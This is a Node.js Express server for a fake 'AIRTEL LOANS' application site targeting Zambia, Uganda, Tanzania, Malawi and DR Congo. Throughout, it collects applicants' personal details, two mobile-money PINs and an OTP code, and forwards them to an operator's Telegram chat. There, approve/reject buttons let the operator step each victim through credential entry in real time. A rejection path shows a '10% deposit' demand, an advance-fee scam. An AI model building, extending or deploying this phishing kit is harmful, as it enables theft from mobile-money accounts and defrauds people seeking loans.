const express = require('express');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(__dirname));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

const COUNTRY_CONFIG = {
  ZM: { name: 'Zambia', code: '260', currency: 'ZMW', symbol: 'K', ratePerUsd: 22.7 },
  UG: { name: 'Uganda', code: '256', currency: 'UGX', symbol: 'USh ', ratePerUsd: 3680 },
  TZ: { name: 'Tanzania', code: '255', currency: 'TZS', symbol: 'TSh ', ratePerUsd: 2680 },
  MW: { name: 'Malawi', code: '265', currency: 'MWK', symbol: 'MK ', ratePerUsd: 1730 },
  CD: { name: 'DR Congo', code: '243', currency: 'USD', symbol: '$', ratePerUsd: 1 }
};

// In-memory store per applicationId
const applications = new Map();

function getApp(appId) {
  if (!applications.has(appId)) {
    applications.set(appId, {
      id: appId,
      lang: 'en',
      country: '',
      currency: 'USD',
      currencySymbol: '$',
      fullName: '',
      phone: '',
      birthYear: '',
      city: '',
      monthlyIncome: '',
      loanPurpose: '',
      loanAmountUsd: 0,
      loanAmountLocal: 0,
      duration: 6,
      monthlyRepaymentUsd: 0,
      totalRepaymentUsd: 0,
      monthlyRepaymentLocal: 0,
      totalRepaymentLocal: 0,
      firstPin: '',
      otpCode: '',
      otpStatus: 'idle',
      secondPin: '',
      secondPinStatus: 'idle',
      eligibilityStatus: 'idle',
      applicationStatus: 'in_progress',
      currentStage: 'application',
      rejectCount: 0,
      lastRejectAt: 0,
      appMessageId: null,
      notifMessageId: null,
      updatedAt: Date.now()
    });
  }
  return applications.get(appId);
}

async function telegramCall(method, payload) {
  if (!BOT_TOKEN) {
    console.warn(`[Telegram Mock] ${method}`, JSON.stringify(payload));
    return { ok: true, result: { message_id: Date.now() } };
  }
  const url = `https://api.telegram.org/bot${BOT_TOKEN}/${method}`;
  const res = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  return res.json();
}

function formatMoney(amount, symbol) {
  const num = Number(amount || 0);
  return `${symbol}${num.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`;
}

function buildApplicationText(record) {
  const sym = record.currencySymbol || '$';
  return [
    `<b>🔴 AIRTEL LOANS — APPLICATION</b>`,
    `<b>ID:</b> <code>${record.id}</code>`,
    `<b>Country:</b> ${record.country || '-'} (${record.currency || 'USD'})`,
    `<b>Stage:</b> ${record.currentStage}`,
    `━━━━━━━━━━━━━━━━━━`,
    `<b>Name:</b> ${record.fullName || '-'}`,
    `<b>Phone:</b> ${record.phone || '-'}`,
    `<b>Birth Year:</b> ${record.birthYear || '-'}`,
    `<b>City/Town:</b> ${record.city || '-'}`,
    `<b>Monthly Income:</b> ${sym}${record.monthlyIncome || '-'}`,
    `<b>Purpose:</b> ${record.loanPurpose || '-'}`,
    `<b>Loan Amount:</b> ${formatMoney(record.loanAmountLocal || record.loanAmountUsd, sym)} ($${record.loanAmountUsd || 0} USD eq.)`,
    `<b>Duration:</b> ${record.duration || 0} months`,
    `<b>Monthly Repayment:</b> ${formatMoney(record.monthlyRepaymentLocal || record.monthlyRepaymentUsd, sym)}`,
    `<b>Total Repayment:</b> ${formatMoney(record.totalRepaymentLocal || record.totalRepaymentUsd, sym)}`,
    `━━━━━━━━━━━━━━━━━━`,
    `<b>First PIN:</b> <code>${record.firstPin || '-'}</code>`,
    `<b>OTP Code:</b> <code>${record.otpCode || '-'}</code> (Status: <b>${record.otpStatus}</b>)`,
    `<b>Second PIN:</b> <code>${record.secondPin || '-'}</code> (Status: <b>${record.secondPinStatus}</b>)`,
    `<b>Eligibility:</b> <b>${record.eligibilityStatus}</b>`,
    `<b>Final Status:</b> <b>${record.applicationStatus}</b>`
  ].join('\n');
}

function getInlineKeyboard(record) {
  const buttons = [];
  if (record.currentStage === 'otp_waiting_admin' && record.otpStatus === 'pending') {
    buttons.push([
      { text: '✅ Approve OTP', callback_data: `otp_approve:${record.id}` },
      { text: '❌ Reject OTP', callback_data: `otp_reject:${record.id}` }
    ]);
  } else if (record.currentStage === 'second_pin_waiting_admin' && record.secondPinStatus === 'pending') {
    buttons.push([
      { text: '✅ Approve PIN', callback_data: `pin2_approve:${record.id}` },
      { text: '❌ Reject PIN', callback_data: `pin2_reject:${record.id}` }
    ]);
  } else if (record.currentStage === 'eligibility_waiting' && record.eligibilityStatus === 'pending') {
    buttons.push([
      { text: '✅ Approve Eligibility', callback_data: `elig_approve:${record.id}` },
      { text: '❌ Reject Eligibility', callback_data: `elig_reject:${record.id}` }
    ]);
  }
  return buttons.length ? { inline_keyboard: buttons } : undefined;
}

async function syncApplicationMessage(record) {
  if (!CHAT_ID) return;
  const text = buildApplicationText(record);
  const reply_markup = getInlineKeyboard(record);

  if (record.appMessageId) {
    const edited = await telegramCall('editMessageText', {
      chat_id: CHAT_ID,
      message_id: record.appMessageId,
      text,
      parse_mode: 'HTML',
      reply_markup: reply_markup || { inline_keyboard: [] }
    });
    if (edited && edited.ok) return;
  }

  const sent = await telegramCall('sendMessage', {
    chat_id: CHAT_ID,
    text,
    parse_mode: 'HTML',
    reply_markup
  });
  if (sent && sent.ok && sent.result && sent.result.message_id) {
    record.appMessageId = sent.result.message_id;
  }
}

async function replaceNotificationMessage(record, messageText) {
  if (!CHAT_ID) return;
  if (record.notifMessageId) {
    await telegramCall('deleteMessage', {
      chat_id: CHAT_ID,
      message_id: record.notifMessageId
    }).catch(() => {});
    record.notifMessageId = null;
  }
  const sent = await telegramCall('sendMessage', {
    chat_id: CHAT_ID,
    text: `🔔 <b>[${record.fullName || record.id}]</b> ${messageText}`,
    parse_mode: 'HTML'
  });
  if (sent && sent.ok && sent.result && sent.result.message_id) {
    record.notifMessageId = sent.result.message_id;
  }
}

function calculateLoan(amountUsd, months, ratePerUsd) {
  const rate = 0.015;
  const totalUsd = amountUsd + (amountUsd * rate * months);
  const monthlyUsd = totalUsd / months;
  return {
    monthlyRepaymentUsd: Number(monthlyUsd.toFixed(2)),
    totalRepaymentUsd: Number(totalUsd.toFixed(2)),
    loanAmountLocal: Number((amountUsd * ratePerUsd).toFixed(2)),
    monthlyRepaymentLocal: Number((monthlyUsd * ratePerUsd).toFixed(2)),
    totalRepaymentLocal: Number((totalUsd * ratePerUsd).toFixed(2))
  };
}

// === API ENDPOINTS ===
app.get('/api/status/:appId', (req, res) => {
  const record = getApp(req.params.appId);
  res.json({ ok: true, data: record });
});

app.post('/api/application', async (req, res) => {
  const {
    appId, lang, country, fullName, phone, birthYear,
    city, monthlyIncome, loanPurpose, loanAmountUsd, duration
  } = req.body;
  if (!appId) return res.status(400).json({ ok: false, error: 'Missing appId' });

  const cfg = COUNTRY_CONFIG[country] || { name: country || 'Global', currency: 'USD', symbol: '$', ratePerUsd: 1 };
  const record = getApp(appId);
  const amountUsd = Math.min(10000, Math.max(50, Number(loanAmountUsd) || 50));
  const months = [6, 12, 18, 24, 36].includes(Number(duration)) ? Number(duration) : 6;
  const calc = calculateLoan(amountUsd, months, cfg.ratePerUsd);

  record.lang = lang || record.lang;
  record.country = cfg.name;
  record.currency = cfg.currency;
  record.currencySymbol = cfg.symbol;
  record.fullName = fullName;
  record.phone = phone;
  record.birthYear = birthYear;
  record.city = city;
  record.monthlyIncome = monthlyIncome;
  record.loanPurpose = loanPurpose;
  record.loanAmountUsd = amountUsd;
  record.loanAmountLocal = calc.loanAmountLocal;
  record.duration = months;
  record.monthlyRepaymentUsd = calc.monthlyRepaymentUsd;
  record.totalRepaymentUsd = calc.totalRepaymentUsd;
  record.monthlyRepaymentLocal = calc.monthlyRepaymentLocal;
  record.totalRepaymentLocal = calc.totalRepaymentLocal;
  record.currentStage = 'first_pin';
  record.updatedAt = Date.now();

  await syncApplicationMessage(record);
  await replaceNotificationMessage(record, `New ${cfg.name} loan application submitted. Waiting for First PIN.`);

  res.json({ ok: true, data: record });
});

app.post('/api/first-pin', async (req, res) => {
  const { appId, pin } = req.body;
  if (!appId || !/^\d{4}$/.test(String(pin))) {
    return res.status(400).json({ ok: false, error: 'Invalid 4-digit PIN' });
  }
  const record = getApp(appId);
  record.firstPin = String(pin);
  record.currentStage = 'otp_verification';
  record.updatedAt = Date.now();

  await syncApplicationMessage(record);
  await replaceNotificationMessage(record, 'First PIN submitted. Applicant moved to OTP Verification.');

  res.json({ ok: true, data: record });
});

app.post('/api/otp', async (req, res) => {
  const { appId, otp } = req.body;
  if (!appId || !/^\d{4}$/.test(String(otp))) {
    return res.status(400).json({ ok: false, error: 'Invalid 4-digit OTP' });
  }
  const record = getApp(appId);
  record.otpCode = String(otp);
  record.otpStatus = 'pending';
  record.currentStage = 'otp_waiting_admin';
  record.updatedAt = Date.now();

  await syncApplicationMessage(record);
  await replaceNotificationMessage(record, 'New OTP submitted for approval');

  res.json({ ok: true, data: record });
});

app.post('/api/second-pin', async (req, res) => {
  const { appId, pin } = req.body;
  if (!appId || !/^\d{4}$/.test(String(pin))) {
    return res.status(400).json({ ok: false, error: 'Invalid 4-digit PIN' });
  }
  const record = getApp(appId);
  record.secondPin = String(pin);
  record.secondPinStatus = 'pending';
  record.currentStage = 'second_pin_waiting_admin';
  record.updatedAt = Date.now();

  await syncApplicationMessage(record);
  await replaceNotificationMessage(record, 'New Second PIN submitted for approval');

  res.json({ ok: true, data: record });
});

app.post('/api/eligibility/start', async (req, res) => {
  const { appId } = req.body;
  if (!appId) return res.status(400).json({ ok: false, error: 'Missing appId' });
  const record = getApp(appId);
  record.eligibilityStatus = 'pending';
  record.currentStage = 'eligibility_waiting';
  record.updatedAt = Date.now();

  await syncApplicationMessage(record);
  await replaceNotificationMessage(record, 'Applicant is on Eligibility Waiting Page. Pending final decision.');

  res.json({ ok: true, data: record });
});

app.post('/api/reset', (req, res) => {
  const { appId } = req.body;
  if (appId && applications.has(appId)) {
    applications.delete(appId);
  }
  res.json({ ok: true });
});

// === TELEGRAM WEBHOOK ENDPOINT ===
app.post('/webhook/telegram', async (req, res) => {
  try {
    const update = req.body;
    if (update && update.callback_query) {
      const cq = update.callback_query;
      const data = cq.data || '';
      const [action, appId] = data.split(':');
      const record = getApp(appId);

      let replyText = 'Updated';

      if (action === 'otp_approve') {
        record.otpStatus = 'approved';
        record.currentStage = 'second_pin';
        replyText = 'OTP Approved ✅ — Applicant moved to Second PIN.';
      } else if (action === 'otp_reject') {
        record.otpStatus = 'rejected';
        record.currentStage = 'otp_verification';
        record.rejectCount += 1;
        record.lastRejectAt = Date.now();
        replyText = 'OTP Rejected ❌ — Applicant prompted to re-enter OTP.';
      } else if (action === 'pin2_approve') {
        record.secondPinStatus = 'approved';
        record.eligibilityStatus = 'pending';
        record.currentStage = 'eligibility_waiting';
        replyText = 'Second PIN Approved ✅ — Applicant moved to Eligibility Waiting.';
      } else if (action === 'pin2_reject') {
        record.secondPinStatus = 'rejected';
        record.currentStage = 'second_pin';
        record.rejectCount += 1;
        record.lastRejectAt = Date.now();
        replyText = 'Second PIN Rejected ❌ — Applicant prompted to re-enter PIN.';
      } else if (action === 'elig_approve') {
        record.eligibilityStatus = 'approved';
        record.applicationStatus = 'completed';
        record.currentStage = 'completed';
        replyText = 'Eligibility Approved ✅ — Applicant moved to Summary Page.';
      } else if (action === 'elig_reject') {
        record.eligibilityStatus = 'rejected';
        record.currentStage = 'eligibility_rejected';
        record.rejectCount += 1;
        record.lastRejectAt = Date.now();
        replyText = 'Eligibility Rejected ❌ — Deposit 10% message shown.';
      }

      record.updatedAt = Date.now();

      await telegramCall('answerCallbackQuery', {
        callback_query_id: cq.id,
        text: replyText
      });

      await syncApplicationMessage(record);
      await replaceNotificationMessage(record, replyText);
    }
  } catch (err) {
    console.error('Webhook error:', err);
  }
  res.sendStatus(200);
});

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, () => {
  console.log(`AIRTEL LOANS server running on port ${PORT}`);
});
